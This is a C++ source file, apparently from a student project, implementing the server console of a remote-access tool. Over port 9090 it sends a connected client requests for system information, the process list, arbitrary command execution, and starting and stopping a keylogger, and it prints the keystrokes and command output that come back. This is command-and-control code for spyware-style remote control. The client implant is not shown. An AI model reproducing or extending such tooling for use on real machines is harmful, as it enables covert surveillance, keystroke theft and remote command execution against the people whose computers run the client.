#include "LPTF_Socket/LPTF_Socket.hpp"
#include "LPTF_Packet/LPTF_Packet.hpp"
#include <iostream>
#include <windows.h>
#include <thread>

void onPacketReceived(SOCKET client, const std::vector<uint8_t>& data)
{
    (void)client;
    LPTF_Packet packet;
    if (!packet.deserialize(data))
        return;

    switch (packet.getType()) {
        case PacketType::RES_SYSINFO:
            std::cout << "\n[SYSINFO]\n" << packet.getPayloadStr() << std::endl;
            break;
        case PacketType::RES_PROCESSES:
            std::cout << "\n[PROCESSES]\n" << packet.getPayloadStr() << std::endl;
            break;
        case PacketType::RES_CMD:
            std::cout << "\n[CMD]\n" << packet.getPayloadStr() << std::endl;
            break;
        case PacketType::RES_KEYLOG:
            std::cout << "\n[KEYLOG]\n" << packet.getPayloadStr() << std::endl;
            break;
        default:
            break;
    }
}

int main()
{
    SetConsoleOutputCP(CP_UTF8);

    LPTF_Socket server;
    server.setCallback(onPacketReceived);

    if (!server.init(9090)) {
        std::cerr << "Échec initialisation du serveur" << std::endl;
        return 1;
    }

    // Thread pour la boucle réseau
    std::thread serverThread([&]() { server.run(); });

    // Menu interactif
    while (true) {
        std::cout << "\n=== MENU SERVEUR ===" << std::endl;
        std::cout << "1. Infos système" << std::endl;
        std::cout << "2. Liste processus" << std::endl;
        std::cout << "3. Exécuter commande" << std::endl;
        std::cout << "4. Démarrer keylog" << std::endl;
        std::cout << "5. Stopper keylog" << std::endl;
        std::cout << "0. Quitter" << std::endl;
        std::cout << "Choix : ";

        int choice;
        std::cin >> choice;

        if (server.getClients().empty()) {
            std::cout << "Aucun client connecté !" << std::endl;
            continue;
        }

        SOCKET client = server.getClients()[0];
        LPTF_Packet packet;
        packet.setStatus(PacketStatus::REQUEST);

        switch (choice) {
            case 1:
                packet.setType(PacketType::GET_SYSINFO);
                break;
            case 2:
                packet.setType(PacketType::GET_PROCESSES);
                break;
            case 3: {
                std::string cmd;
                std::cout << "Commande : ";
                std::cin.ignore();
                std::getline(std::cin, cmd);
                packet.setType(PacketType::EXEC_CMD);
                packet.setPayload(cmd);
                break;
            }
            case 4:
                packet.setType(PacketType::START_KEYLOG);
                break;
            case 5:
                packet.setType(PacketType::STOP_KEYLOG);
                break;
            case 0:
                server.stop();
                serverThread.join();
                return 0;
            default:
                continue;
        }

        server.sendRaw(client, packet.serialize());
    }
}